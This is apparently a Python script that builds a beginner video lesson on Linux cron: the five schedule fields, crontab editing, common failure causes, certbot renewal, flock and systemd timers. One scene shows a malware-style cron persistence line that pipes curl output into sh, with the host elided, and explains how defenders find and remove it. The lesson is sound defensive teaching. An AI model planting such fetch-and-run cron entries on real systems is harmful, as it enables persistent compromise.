"""Linux 34 - cron: jobs at a fixed time."""
from lesson import Lesson
L = Lesson(__file__, "lx34", "cron", dict(
  title="cron: Five Stars That Work While You Sleep | Linux for Cyber Security 34",
  playlist="Linux for Cyber Security",
  description="""You write one line, and from now on, your computer does a job every night, even if you forget it. But the line looks like a secret code: 30 2 * * 1. And very often, the job works by hand, but not at night. In this lesson you learn to read the line, and why it fails.

In this lesson:
- What cron does: it wakes up every minute
- Five fields: minute, hour, day, month, weekday
- Star, slash, comma and line
- crontab -e, and your first job
- Why it works by hand, but not in cron
- Two at the same time, and a computer that was off
- Real applications: a certificate that never runs out, a miner that comes back every minute, and a backup that stopped without a word
- Four common doubts, and three practice questions

Commands in this lesson: crontab -e, crontab -l, sudo crontab -l -u, ls /etc/cron.d, flock, systemctl list-timers

Practise only on systems that are yours, or where you have permission.

Watch the playlist in order. Every video builds on the last one.

#linux #cybersecurity #linuxforbeginners""",
  thumb=dict(lines=["WHAT IS THIS", "SECRET CODE?"], items=[dict(k="block", t="30 2 * * 1", pos=[-4.4, -0.9, 0], size=[7.0, 2.0, 0.9], color="amber", at="0", mono=True), dict(k="block", t="Monday 02:30", pos=[4.4, -0.9, 0], size=[7.0, 2.0, 0.9], color="green", at="0", mono=True, hot=["0"], hold=400)]),
  tags=['linux', 'cron', 'crontab', 'cron job', 'linux automation', 'crontab explained', 'linux persistence', 'linux for beginners', 'learn linux', 'cyber security course']))
T = lambda t, x, y, at, h=0.6, color="white", **k: dict(k="text", t=t, pos=[x, y, k.pop("z", 0.3)], h=h, color=color, at=at, **k)
B = lambda t, x, y, at, size=(3, 1.2, 0.5), color="steel", **k: dict(k="block", t=t, pos=[x, y, k.pop("z", 0)], size=list(size), color=color, at=at, **k)
W = lambda pts, at, color="amber", **k: dict(k="wire", pts=pts, at=at, color=color, r=k.pop("r", 0.07), **k)
G = lambda t, x, y, at, color="green", **k: dict(k="tag", t=t, pos=[x, y, k.pop("z", 1.0)], at=at, color=color, **k)
P = "asha@lab:~$"
line = lambda t, at, **k: dict(t=t, at=at, **k)
cmd = lambda t, at, **k: dict(t=t, p=k.pop("p", P), at=at, type=True, **k)
lap = lambda lines, at="0", x=0, y=-1.7, s=1.12, **k: dict(k="laptop", pos=[x, y, 0], s=s, at=at, title=k.pop("title", "Terminal"), fs=k.pop("fs", 56), lines=lines, **k)



clean = lambda f: (lambda *a, **k: f(*a, **{x: y for x, y in k.items() if y is not None}))
T, B, G = clean(T), clean(B), clean(G)
row = lambda t, y, at="0", c="steel", x=0, w=11, h=0.42, **k: B(t, x, y, at, (w, 0.8, 0.6), c, mono=True, h=h, **k)
def go(x0, x1, y, at="0", c="amber", **k): return W([[x0, y, 0], [(x0 + x1) / 2, y + 0.12, 0.1], [x1, y, 0]], at, c, **k)



STARS = lambda y, vals, at, c="amber", **k: [B(v, -5.6 + i * 2.8, y, at, (2.4, 1.3, 0.9), c, mono=True, h=0.75, d=i * 5, **k) for i, v in enumerate(vals)]
L.scene("hook", "", dict(type="stage", acc="amber", items=[
    row("30 2 * * 1  /home/asha/backup.sh", 3.0, "0", "amber", w=13.6, h=0.65), T("by hand: works", -4.4, 1.2, "0.1", 0.65, "green"), T("at night: nothing", 4.4, 1.2, "0.2", 0.65, "red"), T("no error, no message", 0, -0.4, "0.2", 0.55, "soft", d=16), T("why?", 0, -1.7, "1.0", 0.95, "amber")]),
  "This line makes a backup, while you sleep. It looks like a secret code. |By hand, the script works. |But at night, nothing happens. No error, no message, nothing.",
  "|Why? Nearly everybody who works with Linux has stood in front of this question. In some minutes, you can read the code, and you know the three usual reasons.")
L.scene("title", "", dict(type="title", text="cron", n=34, at="0.1"),
  "Lesson thirty four. |Cron. Jobs at a fixed time.")
L.scene("what", "It wakes up every minute", dict(type="stage", acc="green", items=[
    B("cron", -6.0, 2.7, "0", (3.6, 1.5, 0.9), "green", mono=True, sub="a service"), *[B(t, -2.2 + i * 2.5, 2.7, "0.1", (2.2, 1.1, 0.9), "steel" if i < 3 else "amber", mono=True, h=0.5, d=i * 14) for i, t in enumerate(["02:27", "02:28", "02:29", "02:30"])], T("sleep, look, sleep, look", 1.4, 1.5, "0.1", 0.5, "soft"), B("starts your job", 5.3, 0.4, "0.2", (5.6, 1.2, 0.9), "green", hot=["0.2"]), T("Chronos: the Greek word for time", 0, -1.3, "1.0", 0.5, "soft")]),
  "Cron is a small service, one of the spirits in the background, and it's older than most of its users. |It sleeps nearly all the time. But once in every minute, it wakes up, looks at the clock, and into its lists. |Is there a line for this minute? Then it starts the job. And it goes to sleep again.",
  ("The smallest step is one minute. |The name comes from the Greek word for time. And because it's so simple, it has been working for about fifty years.", "Once a minute: is there something to do?"))
L.scene("five", "Five fields", dict(type="stage", acc="amber", items=[
    *[B(v, -5.6 + i * 2.8, 2.7, a, (2.4, 1.5, 0.9), c, mono=True, h=0.85, hot=[a]) for i, (v, a, c) in enumerate([("30", "0.1", "green"), ("2", "0.2", "blue"), ("*", "0.3", "steel"), ("*", "0.3", "steel"), ("1", "0.4", "amber")])], *[T(t, -5.6 + i * 2.8, 1.5, a, 0.45, c, d=8) for i, (t, a, c) in enumerate([("minute", "0.1", "green"), ("hour", "0.2", "blue"), ("day", "0.3", "soft"), ("month", "0.3", "soft"), ("weekday", "0.4", "amber")])], T("from small to big", 0, 0.2, "1.0", 0.55, "soft"), T("every Monday, at half past two in the night", 0, -1.3, "1.1", 0.65, "green")]),
  "And now the code. There are five fields. |First the minute, thirty. |Then the hour, two. |Then the day, and the month. A star means, every one. |And at the end, the weekday. One is Monday. Zero and seven are both Sunday.",
  ("|So it goes from small to big, only the weekday comes last. |Read it aloud. Minute thirty, hour two, every day, every month, but only on Monday. So, every Monday at half past two.", "minute  hour  day  month  weekday"))
L.scene("signs", "Four more signs", dict(type="stage", acc="violet", items=[
    *[B(t, -4.6, 3.2 - i * 1.4, a, (6.6, 1.1, 0.9), c, mono=True, hot=[a], h=0.6) for i, (t, a, c) in enumerate([("*/15 * * * *", "0.1", "green"), ("0 9-17 * * 1-5", "0.2", "blue"), ("0 6,18 * * *", "0.3", "amber"), ("* 2 * * *", "1.0", "red")])], *[T(t, 4.2, 3.2 - i * 1.4, a, 0.48, c, d=8) for i, (t, a, c) in enumerate([("every 15 minutes", "0.1", "green"), ("each hour, 9 to 17, Mon to Fri", "0.2", "blue"), ("at 6 and at 18", "0.3", "amber"), ("60 times, from 2:00 to 2:59!", "1.0", "red")])]]),
  "With some signs, you can say more. |Star, slash, fifteen, that's every fifteen minutes. |A line means from, to. Here, every full hour in the working time. |A comma means, and. At six, and at eighteen.",
  ("And here's a famous mistake. |Somebody wants a job at two o'clock, and writes a star for the minute. But a star means every minute. So the backup starts sixty times! For two o'clock, you need a zero in front.", "A star is not \"nothing\". It is \"every\""))
L.scene("edit", "Your first job", dict(type="stage", acc="green", items=[
    lap([cmd("crontab -e", "0.1", p="$"), line("30 2 * * * /home/asha/backup.sh", "0.2", color="amber", hl="0.2"), line("    >> /home/asha/backup.log 2>&1", "0.3", color="green", hl="0.3"), line("", "1.0"), cmd("crontab -l", "1.0", p="$")], x=-2.8, s=1.28, fs=48), T("e = edit", 6.3, 2.8, "0.1", 0.5, "blue"), T("keep the output!", 6.3, 1.4, "0.3", 0.45, "green"), T("l = list", 6.3, 0.0, "1.0", 0.5, "blue"), T("-r = all gone!", 6.3, -1.0, "1.1", 0.5, "red")]),
  "Every user has their own list. |Cron tab, E, opens it. |Here's the time, and the full path of the script. |And please add this. It writes everything that the script says into a file, errors too. You know this from the lesson about arrows. Without it, you're blind.",
  "|With L, you see your list. |And be careful, R is right next to E on the keyboard. It removes the whole list, normally without a question. So keep a copy.")
L.scene("why", "Works by hand, not in cron", dict(type="stage", acc="red", items=[
    *[B(t, -5.7 + i * 5.7, 2.7, a, (5.2, 1.8, 0.9), c, sub=u, hot=[a], h=0.52) for i, (t, u, a, c) in enumerate([("another PATH", "only /usr/bin and /bin", "0.1", "red"), ("another folder", "it starts in your home", "0.2", "amber"), ("nobody there", "no screen, no password", "0.3", "violet")])], T("full paths:  /usr/local/bin/tool,  /home/asha/data", 0, 0.7, "1.0", 0.5, "green"), T("% means: new line.  write  \\\\%", 0, -0.4, "1.1", 0.5, "amber", mono=True), T("test it like cron:  env -i /bin/sh backup.sh", 0, -1.7, "1.2", 0.5, "blue", mono=True)]),
  "So why does it work by hand, and not at night? There are three usual reasons. |Cron has a much shorter path. Your tool in U S R, local, bin isn't found. |It starts in your home, not in the folder where you tested. |And nobody's there. If something asks for a password, it waits, or stops.",
  ("|So write full paths, everywhere. |Another trap is the percent sign. In this list, it means a new line, so put a backslash in front. |And you can test your script with an empty environment, by hand. If it works like this, it works at night.", "Cron doesn't know your shell"))

L.scene("app1", "Real application 1: a lock that never runs out", dict(type="stage", acc="green", items=[
    B("https", -6.0, 2.8, "0", (3.8, 1.4, 0.9), "green", mono=True, sub="the lock in the browser"), T("the certificate: 90 days", 0.6, 3.1, "0.1", 0.6, "amber"), T("day 91: a big red warning", 0.6, 2.2, "0.1", 0.45, "red", d=14), row("0 */12 * * *  certbot -q renew", 0.5, "0.2", "blue", w=12, h=0.6, hot=["0.2"]), T("twice a day: is it running out soon?", 0, -0.7, "1.0", 0.5, "soft"), T("millions of websites, and nobody has to remember", 0, -1.8, "1.1", 0.5, "green")]),
  "Application one. The small lock in your browser needs a certificate. |From the free service Let's Encrypt, it was made for ninety days, and the time gets even shorter. If you forget it, all visitors see a red warning. |So the program certbot comes with a job like this one, or with a timer of system D.",
  ("|Twice a day, it asks, is it running out soon? Mostly, the answer is no, and nothing happens. |But once in a while, it gets a new one. So millions of websites stay safe, and nobody has to remember it.", "Short life + automatic = safe"))
L.scene("app2", "Real application 2: it comes back every minute", dict(type="stage", acc="red", items=[
    B("kdevtmpfsi", -5.6, 2.9, "0", (5.0, 1.3, 0.9), "red", mono=True, h=0.5), T("stopped!", -1.2, 2.9, "0.1", 0.55, "green"), T("60 seconds later ...", 3.6, 2.9, "0.2", 0.55, "red"), row("* * * * *  curl http://... | sh", 1.2, "0.3", "red", w=12, h=0.6, hot=["0.3"]), T("Kinsing really does this", 0, 0.2, "0.3", 0.45, "soft", d=14), row("$ sudo ls /var/spool/cron/crontabs /etc/cron.d", -1.4, "1.0", "green", w=14.4, h=0.48)]),
  "Application two. Do you remember the miner with the nearly right name? |You stop it, and |one minute later, it's there again. |Five stars! It has written itself into a list of cron, and loads itself again, every single minute. That's really how this malware works.",
  ("So a defender never only stops the process. |They look into all lists. The ones of every user, and the folder for the system. First remove the line, then the program. Otherwise, you play this game all night.", "First the line, then the process"))
L.scene("app3", "Real application 3: the backup that stopped silently", dict(type="stage", acc="amber", items=[
    *[B(t, -6.6 + i * 2.2, 2.7, "0.1", (1.9, 1.1, 0.9), "green" if i < 3 else "red", h=0.42, d=i * 9) for i, t in enumerate(["Mon", "Tue", "Wed", "Thu", "Fri", "Sat", "Sun"])], T("disk full since Thursday. nobody noticed", 0, 1.3, "0.2", 0.55, "red"), B("backup.sh && curl https://watch.example/ok", 0, -0.2, "1.0", (14.0, 1.2, 0.9), "green", mono=True, h=0.48, hot=["1.0"]), T("no \"ok\" until 3:00?  alarm!", 0, -1.6, "1.1", 0.6, "amber")]),
  "Application three. A backup runs every night. |On Thursday, the disk is full. Cron doesn't care, it only starts things. Who notices it? |Nobody, until the day when you need the backup.",
  ("The clever idea is to turn it round. |The script says okay, only if everything went well. Two ampersands, you know them. |And another machine waits for this okay. If it doesn't come, there's an alarm. So silence isn't good news any more, it's the alarm.", "Silence must be the alarm"))

L.doubts(
  ("The computer was off at 2:30", [B("cron", -4.6, 2.6, "0.1", (5.6, 1.5, 0.9), "red", mono=True, sub="missed is missed"), B("anacron, timer", 4.6, 2.6, "0.2", (6.4, 1.5, 0.9), "green", mono=True, sub="does it later", hot=["0.2"]), T("Persistent=true", 4.6, 1.2, "0.2", 0.45, "soft", mono=True, d=12)], "red",
    ("My laptop was off at half past two. Is the job done later? |Not by cron. What's missed is missed. |Anacron, or a timer of system D, does it as soon as the machine is on again.", "")),
  ("The old job still runs, the new one starts", [T("job 1 needs 20 minutes", 0, 2.9, "0", 0.55, "amber"), T("every 15 minutes: job 2!", 0, 2.0, "0", 0.55, "red", d=12), B("flock -n /tmp/b.lock ./backup.sh", 0, 0.4, "0.1", (12.0, 1.3, 0.9), "green", mono=True, hot=["0.1"])], "amber",
    ("What if the old job is still working, and the next one starts? |Then there are two, and later ten. F lock takes a key. If somebody has it, the new job goes home at once.", "")),
  ("cron or a systemd timer?", [B("cron", -4.6, 2.6, "0.1", (5.6, 1.5, 0.9), "amber", mono=True, sub="one line, everywhere"), B("timer", 4.6, 2.6, "0.2", (5.6, 1.5, 0.9), "blue", mono=True, sub="log, late start, cage", hot=["0.2"]), T("systemctl list-timers", 0, 0.6, "0.2", 0.6, "soft", mono=True, d=14)], "blue",
    ("What's better, cron, or a timer of system D? |Cron is one line, and it's everywhere. |A timer needs two small files, but it writes a log, and can catch up. On a modern Linux, look at both lists.", "")),
  ("As whom does my job run?", [T("your list: as you", 0, 2.8, "0.1", 0.7, "green"), row("30 2 * * *  root  /usr/bin/tool", 1.3, "0.2", "red", w=11.4, h=0.55), T("/etc/cron.d has one field more: the user", 0, 0.2, "0.2", 0.5, "soft", d=12)], "violet",
    ("With whose rights does it run? |In your list, with yours. |In the folder of the system, there's one more field, for the user. If a script there can be changed by everybody, everybody can become root. So check its rights.", "")))
L.scene("practice", "Try it yourself: three questions", dict(type="stage", acc="violet", items=[
    row("0 0 1 * *", 2.8, "0", "amber", w=8.0, h=0.85, until="1.0"), T("when?", 0, 1.4, "0", 0.55, "soft", until="1.0", d=10), T("midnight, on day 1 of every month", 0, 0.0, "0.1", 0.75, "green", until="1.0"),
    T("every 5 minutes", 0, 2.8, "1", 0.85, until="2.0"), row("*/5 * * * *", 0.8, "1.1", "green", w=9.0, h=0.85, hot=["1.1"], until="2.0"),
    row("0 3 * * * python3 report.py", 2.8, "2", "red", w=12, h=0.6), T("two weak points", 0, 1.6, "2", 0.55, "soft", d=10), T("full path of the script.  no log", 0, 0.0, "2.1", 0.75, "green")]),
  "Your turn. Question one. When does this run? |At midnight, on the first day of every month.",
  "Question two. You want a job every five minutes. |Star, slash, five, and four stars.",
  "Question three. What's weak in this line? |The script has no full path, and nothing is written into a log. If it fails, you'll never know why.")
L.scene("recap", "Recap", dict(type="cards", acc="green", items=[
    dict(big="5 fields", color="amber", at="0.1", lines=["minute, hour, day,", "month, weekday"]), dict(big="*", color="blue", at="0.2", lines=["means every,", "not nothing"]), dict(big="paths", color="red", at="0.3", lines=["full ones, and", "a log"]), dict(big="look", color="green", at="0.4", lines=["who has a line", "in there?"])]),
  "Let us put it together. |Five fields, from the minute to the weekday. |A star means every, and not nothing. |Write full paths, and keep the output. |And as a defender, look who has written a line there.",
  "Now write a job that puts the date into a file, every minute. Look at it for three minutes, and then remove it again.")
L.scene("end", "", dict(type="end", next="Disks, mount and df"),
  "In our story, the disk was full, and nobody noticed. But how do you see how much space is left? And what does it mean that a U S B stick appears as a folder in the middle of the tree? That's the next video. See you there.")
L.save()
